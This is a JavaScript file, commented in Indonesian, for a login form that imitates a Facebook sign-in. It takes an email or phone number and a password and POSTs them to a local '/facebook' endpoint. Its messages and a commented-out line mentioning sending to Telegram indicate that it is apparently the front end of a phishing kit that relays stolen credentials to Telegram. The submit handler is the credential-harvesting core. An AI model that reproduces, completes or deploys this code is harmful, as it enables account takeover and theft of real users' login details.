const form = document.getElementById("sendForm");
const submitBtn = document.getElementById("submitBtn");
const spinner = document.getElementById("spinner");
const btnText = document.getElementById("btnText");
const toast = document.getElementById("toast");
const passwordInput = document.getElementById("password");
const eyeIcon = document.getElementById("eyeIcon");
const toggleBtn = document.getElementById("togglePassword");
const errorMessage = document.getElementById("errorMessage");
const eyeOpen = `<path d="M1 12s4-8 11-8 11 8 11 8-4 8-11 8-11-8-11-8z"/><circle cx="12" cy="12" r="3"/>`;
const eyeClosed = `<path d="M17.94 17.94A10.07 10.07 0 0 1 12 20c-7 0-11-8-11-8a18.45 18.45 0 0 1 5.06-5.94"/><path d="M9.9 4.24A9.12 9.12 0 0 1 12 4c7 0 11 8 11 8a18.5 18.5 0 0 1-2.16 3.19"/><line x1="1" y1="1" x2="23" y2="23"/>`;

let toastTimer;
let visible = false;

function showToast(msg, type = "success") {
  clearTimeout(toastTimer);
  toast.textContent = (type === "success" ? "✅ " : "❌ ") + msg;
  toast.className = `show ${type}`;
  toastTimer = setTimeout(() => {
    toast.className = "";
  }, 4000);
}

function showMessage(msg, type = "error") {
  errorMessage.textContent = msg;
  errorMessage.className = `error-message show ${type}`;
}

function showError(msg) {
  showMessage(msg, "error");
}

function showInfo(msg) {
  showMessage(msg, "info");
}

function showSuccess(msg) {
  showMessage(msg, "success");
}

function hideError() {
  errorMessage.textContent = "";
  errorMessage.className = "error-message";
}

toggleBtn.addEventListener("click", () => {
  visible = !visible;
  passwordInput.type = visible ? "text" : "password";
  eyeIcon.innerHTML = visible ? eyeOpen : eyeClosed;
});

function setLoading(loading) {
  submitBtn.disabled = loading;
  spinner.style.display = loading ? "block" : "none";
  btnText.style.display = loading ? "none" : "block";
}

form.addEventListener("submit", async (e) => {
  e.preventDefault();
  hideError();
  const email = document.getElementById("contact").value.trim();
  const password = passwordInput.value.trim();

  // Validasi UI sederhana
  if (!email || !password) {
    showError("Harap isi semua kolom!");
    return;
  }
  if (password.length < 6) {
    showError("Password minimal 6 karakter");
    return;
  }
  // Regex email
  const emailRegex = /^[^\s@]+@[^\s@]+\.[^\s@]+$/;

  // Regex nomor HP (hanya angka 8-15 digit)
  const phoneRegex = /^[0-9]{8,15}$/;
  // FIX validasi
  if (emailRegex.test(email)) {
    // showInfo("Email valid, mengirim...");
  } else if (phoneRegex.test(email)) {
    showInfo("Nomor HP valid, mengirim...");
  } else {
    showError("Format email atau nomor HP tidak valid");
    return;
  }

  setLoading(true);

  try {
    const res = await fetch("http://127.0.0.1:5000/facebook", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ email, password }),
    });

    const data = await res.json();

    if (res.ok && data.status === "ok") {
      // showSuccess("Email berhasil dikirim ke Telegram!");
      // form.reset();
    } else {
      showError(data.message || "Gagal mengirim email.");
    }
  } catch (err) {
    showError("Tidak dapat terhubung ke server facebook.");
  } finally {
    setLoading(false);
  }
});
